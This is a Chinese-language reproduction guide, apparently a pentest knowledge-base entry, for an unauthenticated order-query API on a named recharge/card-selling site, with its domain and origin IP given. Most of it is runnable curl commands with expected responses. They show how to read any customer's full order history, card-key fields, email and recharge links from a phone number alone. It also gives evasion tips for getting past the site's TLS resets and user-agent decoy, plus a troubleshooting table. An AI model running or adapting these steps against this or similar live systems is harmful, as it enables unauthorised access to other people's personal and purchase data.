# 订单查询接口零鉴权 + 无归属校验（任意订单号/手机号读全量订单）

## 适用场景
自研代充/发卡站（Flask/Werkzeug 后端），订单查询接口只按请求体里的 `order_id` 或 `contact_info` 查库，既不校验会话/签名，也不校验手机号与订单的归属关系。

## 前置条件
- 零账号、零 Cookie、零 Token、零签名头、零 `X-Visitor-Id`。
- 目标域名 HTTPS 可能被 RST，需 **IP + Host 头** 直连：`https://<ORIGIN_IP>` + `Host: <DOMAIN>`，并带浏览器 UA；全程 `curl --noproxy '*'`（平台/本机 mitm 代理会改写响应或 TLS EOF = 假阴性）。
- 只需一个已知订单号 **或** 一个 11 位手机号。
- 注意前置防护：该源站对 **curl 默认 UA 会统一返回 200/16B `{"success":true}` 伪成功**（见 kb `how2cs-origin-ua-dispatch-catchall-fake-success`），必须换浏览器 UA，否则所有路径看起来都"成功"，会误判为空实现或误报。

## 复现步骤

### 0) 通道自检（每窗口首尾各一次）
```bash
IP='81.71.137.211'; H='gpt.how2cs.cn'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS -k --noproxy '*' -A "$UA" "https://$IP/api/order/prices" -H "Host: $H" \
  -w '\n[http=%{http_code} %{size_download}B]\n'
# 期望 200 / 824B 业务 JSON：{"amount":179.0,"claude_amount":189.0,...,"gptplus_amount":189.0,...}
# 若为 207B nginx 拦截页或 16B {"success":true} → 通道降级，先修通道再判
```

### 1) 建一笔自控未支付订单（作为对照基线，非漏洞点）
```bash
curl -sS -k --noproxy '*' -A "$UA" -X POST "https://$IP/api/order/create-v3" \
  -H "Host: $H" -H 'Content-Type: application/json' \
  --data '{"product_type":"recharge","contact_info":"19900000001","phone_country_code":"+86","email":"zzq19900000001@example.com"}'
# 200/371B {"amount":179.0,"order_id":"GETGPT20261111HKUINM6082B28C","payment_status":"pending","status":"pending",...}
```
注意：
- `phone_country_code` 必须是**字符串** `"+86"`；`"86"` 或数字 `86` 会返回「手机区号格式不正确」。
- 已知假号 `19999999999`/`13800138000` 会被前端黑名单拦下，用 `19900000001` 这类号段。

### 2) 自控单基线（记录字节数与字段）
```bash
curl -sS -k --noproxy '*' -A "$UA" -X POST "https://$IP/api/order/query" \
  -H "Host: $H" -H 'Content-Type: application/json' \
  --data '{"order_id":"GETGPT20261111HKUINM6082B28C"}'
# 200/916B orders[0] 约 30 字段：order_id/payment_no/amount=179.0/payment_status=pending/status=pending/
# product_type=recharge/payment_channel=alipay/created_at/payment_expires_at/qr_code/
# card_key=null/card_status=not_issued/bound_email=null/email=null/recharge_url=[]/customer_note=null/coupon_code=null/token=null
```

### 3) ★核心：归属校验缺失（附一个完全不一致的手机号）
```bash
curl -sS -k --noproxy '*' -A "$UA" -X POST "https://$IP/api/order/query" \
  -H "Host: $H" -H 'Content-Type: application/json' \
  --data '{"order_id":"GETGPT20261111HKUINM6082B28C","contact_info":"19900000002"}'
# 期望（若正确校验）：403/404；实测：200/916B，响应体与步骤 2 【逐字节完全一致】
# 19900000002 与下单手机号 19900000001 无关，服务端不校验归属
```

### 4) ★核心：仅凭手机号即可查单（不需要订单号）
```bash
curl -sS -k --noproxy '*' -A "$UA" -X POST "https://$IP/api/order/query" \
  -H "Host: $H" -H 'Content-Type: application/json' \
  --data '{"contact_info":"19900000001"}'
# 200/916B，orders 为数组，可返回该号码名下全部订单
```

### 5) 反证：排除"任意单号都返回"的空实现
```bash
# 订单号末位 +1 / -1
curl -sS -k --noproxy '*' -A "$UA" -X POST "https://$IP/api/order/query" \
  -H "Host: $H" -H 'Content-Type: application/json' \
  --data '{"order_id":"GETGPT20261111HKUINM6082B28D"}'
# 404/90B {"error":"未找到相关订单","orders":[],"query_not_found":true}
```
说明确为真实查库 + 存在性判断，不是桩；也说明订单号随机段为 14 位大写字母数字（`GETGPT`+`YYYYMMDD`+14 位随机，共 22 位随机空间），邻号枚举不可行。

## 判据（缺一不可）
1. 零凭据（无 Cookie / Token / 签名 / X-Visitor-Id）即可拿到 200 + 完整订单对象。
2. `order_id` + **不匹配的** `contact_info` 仍返回 200，且响应体与仅 `order_id` 时**逐字节一致**。
3. 仅 `contact_info`（11 位手机号）也能拉出该号码名下订单数组。
4. 订单号 ±1 返回 404 + `query_not_found:true`（证明真实查库、非空实现）。

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| 任意路径 200/16B `{"success":true}` | 前置防护按 UA 分流，curl 默认 UA 被喂假成功；换浏览器 UA |
| HTTP 000 / TLS RST / 524 | 域名直连被重置；改用 `https://<ORIGIN_IP>` + `Host: <DOMAIN>`，且 `--noproxy '*'` |
| 207B 固定页 | nginx 拦截页/通道降级，先做 `/api/order/prices` 824B 自检 |
| 建单返回「手机区号格式不正确」 | `phone_country_code` 必须是字符串 `"+86"` |
| 建单返回黑名单/风控 | 换非黑名单号段（如 19900000001） |
| 查询 404 | 订单号确实不存在，或随机段抄错（大小写敏感） |
| 查询 500 / 空数组 | 请求体缺 `order_id` 且 `contact_info` 格式非 11 位 |

## 影响边界（如实）
本次自控订单处于 `pending`/未支付，`card_key=null`、`card_status=not_issued`，**"直接读到有效兑换凭证"未实测**；但接口零鉴权 + 无归属校验 + 手机号可作唯一检索键已确证：任意已知他人手机号（社区晒单、客服对话、邀请码页等）即可只读拉取该用户全部历史订单、兑换凭证字段、绑定邮箱与充值链接。